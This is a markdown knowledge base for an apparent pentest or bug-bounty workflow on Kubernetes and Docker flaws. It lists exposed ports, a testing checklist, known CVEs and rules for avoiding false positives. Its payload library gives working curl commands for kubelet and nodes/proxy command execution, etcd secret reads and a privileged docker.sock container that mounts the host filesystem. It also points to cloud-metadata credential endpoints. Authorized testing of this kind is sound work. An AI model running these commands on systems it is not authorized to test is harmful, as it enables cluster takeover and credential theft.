# Kubernetes / Docker Infra — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting. These are RCE/credential-disclosure-class findings —
> house rule: prove state change or data read, never infer impact from a status code alone.

## Attacker Model / Fingerprinting

- K8s ports: `443/6443` (API server), `8443`/`8001`/`8000` (dashboard/proxy), `10250` (kubelet
  HTTPS, exec/run), `10255`/`10256` (kubelet read-only HTTP, info-disclosure only), `2379`/`2380`
  (etcd client/peer), `4194` (cAdvisor), `9090`/`9100` (Prometheus/node-exporter),
  `30000-30010` (NodePort range).
- Docker: `2375`/`2376` (daemon API, plain/TLS), `/var/run/docker.sock` (Unix socket — reachable
  via SSRF/LFI if a web app on the host can be coerced to read/write it).
- API server fingerprint: `GET https://host:6443/version` → `{"gitVersion":"v1.29.x",...}`
  (usually anonymous); `GET /api` → APIVersions list pre-auth; `GET /healthz`.
- Docker registry: `GET /v2/_catalog` → `{"repositories":[...]}`; header
  `Docker-Distribution-Api-Version: registry/2.0`.
- Cloud-metadata pivot from an SSRF foothold reaching a K8s node: AWS IMDS
  `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (v1) or the
  `X-aws-ec2-metadata-token` v2 flow; Azure `http://169.254.169.254/metadata/instance?...` with
  `Metadata: true`; GCP `http://metadata.google.internal/computeMetadata/v1/...` with
  `Metadata-Flavor: Google`.

## Testing Checklist

1. **Fingerprint + version first.** `gitVersion` from `/version` gates every K8s CVE below;
   runc version (from container escape surfaces) gates the Leaky Vessels class.
2. **API server anon/low-priv check — never trust a bare 200.** POST a `SelfSubjectReview`
   to `/apis/authentication.k8s.io/v1/selfsubjectreviews` to see your identity, then a
   `SelfSubjectRulesReview`/`SelfSubjectAccessReview` to `authorization.k8s.io/v1/...` to see
   your REAL verbs before claiming any impact. Only escalate to "read a real Secret" once the
   access review says `allowed: true`.
3. **Kubelet 10250 — `/run` first, `/exec` done right.** `/run/<ns>/<pod>/<container>` (POST,
   `cmd=id`) returns command output directly. `/exec/...` is a SPDY/WebSocket stream — a plain
   POST returns a 302 to a stream path, NOT the command output; use `kubeletctl` or a
   websocat/SPDY client to read it. Do not conclude "patched" from an empty body on a plain POST
   to `/exec`.
4. **10255/10256 is read-only, no exec/run.** `/pods`, `/stats`, `/metrics` only — info
   disclosure. Never call a 10255 hit "kubelet RCE."
5. **API-server-mediated kubelet RCE via `nodes/proxy`.** If 10250 is firewalled but you hold a
   token with `nodes/proxy` rights, route through
   `/api/v1/nodes/<node>/proxy/run/<ns>/<pod>/<container>` — reaches the kubelet using your
   (possibly low-priv) API-server-trusted identity. This is the primary 2024-2026 vector when
   direct kubelet access is blocked.
6. **etcd 2379 unauth.** `etcdctl get / --prefix --keys-only` or the HTTP/JSON v3 gateway
   (`POST /v3/kv/range` with base64 key/range_end). Secrets are plaintext UNLESS
   `EncryptionConfiguration` is set — don't claim "plaintext secrets" without showing decoded
   bytes. A `200` from peer port `2380` or a TLS handshake error is NOT unauth client access.
7. **Service-account token abuse.** Decode any captured bearer token (`cut -d. -f2 | base64
   -d`) and check `aud` (must match the API-server audience, not e.g. `vault`) and `exp`
   (projected tokens rotate ~1h) before assuming it authenticates anywhere.
8. **docker.sock exposure** (via SSRF/LFI reaching the socket, or direct exposure on 2375/2376):
   `curl --unix-socket /var/run/docker.sock http://localhost/v1.41/info` to confirm, then (only
   with authorization) create a privileged container bind-mounting host `/` to read a host-only
   file (`/etc/hostname`) as the impact artifact — distinct from the container's own hostname.
9. **runc/container-escape CVE gate**: CVE-2024-21626 (Leaky Vessels, runc ≤1.1.11, leaked
   `/proc/self/fd/<n>` host FD via `WORKDIR`/cwd), CVE-2019-5736 (overwrite host `/proc/self/exe`
   from inside a container), CVE-2022-0492 (cgroups v1 `release_agent` with `CAP_SYS_ADMIN`) —
   check the container's actual capabilities/runc version before asserting any of these.
10. **Dashboard skip-login check.** `GET https://host:8443/api/v1/secret/default`,
    `/api/v1/pod/default`, `/api/v1/namespace` — these are `<resource>` not `<resource>/<id>`
    paths; a 200 on the HTML shell alone is just the login page, only a 200 with real resource
    JSON under `/api/v1/<resource>/<ns>` proves token-less data access.
11. **Helm 2 / Tiller remnant** (gRPC port 44134, historically no auth) — full cluster access as
    Tiller's (usually over-privileged) service account if it answers.
12. **Admission webhook enumeration**: list
    `validatingwebhookconfigurations`/`mutatingwebhookconfigurations` — a `clientConfig.url`
    pointing at an external or attacker-influenced host is an SSRF/bypass surface in its own
    right.
13. **Ingress-NGINX "IngressNightmare" (CVE-2025-1974)**: if the admission controller (`:8443`,
    sometimes externally exposed) is reachable, a crafted `AdmissionReview` for an Ingress
    object can inject arbitrary NGINX config → RCE in the controller pod → cluster compromise
    via its (usually powerful) SA. Version-gate on controller <1.11.5/<1.12.1.
14. **EphemeralContainers escalation**: with `pods/ephemeralcontainers` or pod-create rights,
    attach a debug container sharing host namespaces (`kubectl debug node/<node> -it
    --image=busybox` or a PATCH with `hostPID`/`privileged: true`) to escape pod → node.
15. **Docker registry/config leaks**: `/v2/_catalog` (image list), `/.docker/config.json`,
    `/.dockercfg`, `docker-compose.yml`/`.yaml`/`.bak` — registry auth and service env secrets.

## Technique / Payload Library

```bash
# API-server privilege check honestly
curl -sk "$SRV/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" -X POST \
  -H 'Content-Type: application/json' \
  -d '{"kind":"SelfSubjectRulesReview","apiVersion":"authorization.k8s.io/v1","spec":{"namespace":"default"}}'

# Kubelet /run primitive (correct, synchronous)
curl -sk -X POST "https://$TARGET:10250/run/$NS/$POD/$CTR" -d "cmd=id"

# API-server-mediated exec via nodes/proxy
curl -sk -X POST -H "Authorization: Bearer $TOKEN" \
  "$SRV/api/v1/nodes/$NODE/proxy/run/$NS/$POD/$CTR" -d "cmd=id"

# etcd v3 HTTP gateway range query (base64 "/" == "Lw==")
curl -s "http://$TARGET:2379/v3/kv/range" -H 'Content-Type: application/json' \
  -d '{"key":"L3JlZ2lzdHJ5L3NlY3JldHM=","range_end":"L3JlZ2lzdHJ5L3NlY3JldHQ=","limit":20}'

# docker.sock privileged-container host read (impact artifact = node's /etc/hostname)
curl -s --unix-socket /var/run/docker.sock -H 'Content-Type: application/json' \
  -X POST http://localhost/v1.41/containers/create?name=poc \
  -d '{"Image":"alpine","Cmd":["cat","/host/etc/hostname"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}'
```

## Known CVEs (high-signal sample)

- CVE-2018-1002105 — API-server proxy-upgrade flaw; unauth/low-priv user escalates to
  backend-identity requests → cluster-admin. Fingerprint `gitVersion` <1.10.11/1.11.5/1.12.3.
- CVE-2024-21626 "Leaky Vessels" — runc ≤1.1.11, host-FD leak via `WORKDIR`/cwd → container→host
  escape.
- CVE-2019-5736 — runc, overwrite host `/proc/self/exe` from inside a container → host root on
  next invocation.
- CVE-2022-0492 — cgroups v1 `release_agent` write with `CAP_SYS_ADMIN` → host escape.
- CVE-2020-8558 — kube-proxy host-network trust bug; loopback-only services (incl. read-only
  kubelet) reachable from other pods/adjacent hosts via the node IP.
- CVE-2022-3294 — kube-apiserver node-address validation; proxy-to-internal SSRF/node
  impersonation via the proxy subresource.
- CVE-2025-1974 (+ CVE-2025-1097/1098/24513/24514) — Ingress-NGINX "IngressNightmare" admission-
  controller RCE.
- CVE-2019-11248 — kubelet `/debug/pprof` exposed unauthenticated on the healthz port — DoS/info
  leak (CVSS 8.2).
- CVE-2019-9946 — CNI portmap plugin firewall misconfiguration exposing hostPort-mapped
  container ports.

## Known False-Positive Patterns

- **Anon `200` on `/api/v1/namespaces` ≠ cluster-admin.** The API server returns `200` with an
  RBAC-filtered (often empty `items:[]`) list to almost any principal. Require a
  SelfSubjectRulesReview showing privileged verbs, then an actual Secret value read, before
  claiming impact.
- **10255 ≠ 10250.** Read-only kubelet has no exec/run; never report "kubelet RCE" off a 10255
  hit.
- **`/exec` plain-POST returning no body is NOT "patched."** It returned a 302 to a stream
  location you didn't follow — confirm with a proper SPDY/WebSocket client before concluding
  either way.
- **Captured SA token may be dead or wrong-audience.** Decode `aud`/`exp` before claiming reuse;
  a non-API-server audience (e.g. `vault`) will never authenticate to the API.
- **etcd plaintext assumption.** If `EncryptionConfiguration` is enabled, Secret values in etcd
  are ciphertext; show decoded bytes, don't assume.
- **Version-gated CVEs need the actual version match**, not just port-open — the PoC output is
  the proof, a version match is only a lead.
- **Dashboard `200` on the HTML shell is just the login page** — only a `200` with real resource
  JSON under `/api/v1/<resource>/<ns>` proves token-less access.

## Evidence Requirements

- API anon: SelfSubjectRulesReview output showing privileged verbs AND a real (redacted) Secret
  value.
- Kubelet: literal `id`/`hostname` output from 10250 `/run`, or a completed `/exec` stream — not
  a bare 302.
- `nodes/proxy` RCE: command output returned through the proxy path with your token.
- etcd: decoded Secret bytes (redacted), not just a key listing.
- docker.sock/runc escape: the NODE's host file content (distinct from the container's).
- Any blind/outbound hop (SSRF→IMDS→K8s, egress test): OOB confirmation via Collaborator/
  interactsh per AGENTS.md §12 — a delayed response or echoed URL alone is not proof.

## Related Writeups

- `writeups/processed/remote-code-execution-rce-rce-jenkins-instance*.md` — same family
  ("internal ops tool left open to the internet") as exposed Tiller/dashboard/docker.sock here;
  cross-reference `memory/targets/cicd-security.md`.

## Sources

- `skills2/skills2/hunt-k8s/SKILL.md` (primary — comprehensive phased methodology, chain table,
  false-positive killers, validation checklist)
- `skills2/skills2/enriched-security-skills/kubernetes/SKILL.md`,
  `enriched-security-skills/docker/SKILL.md`
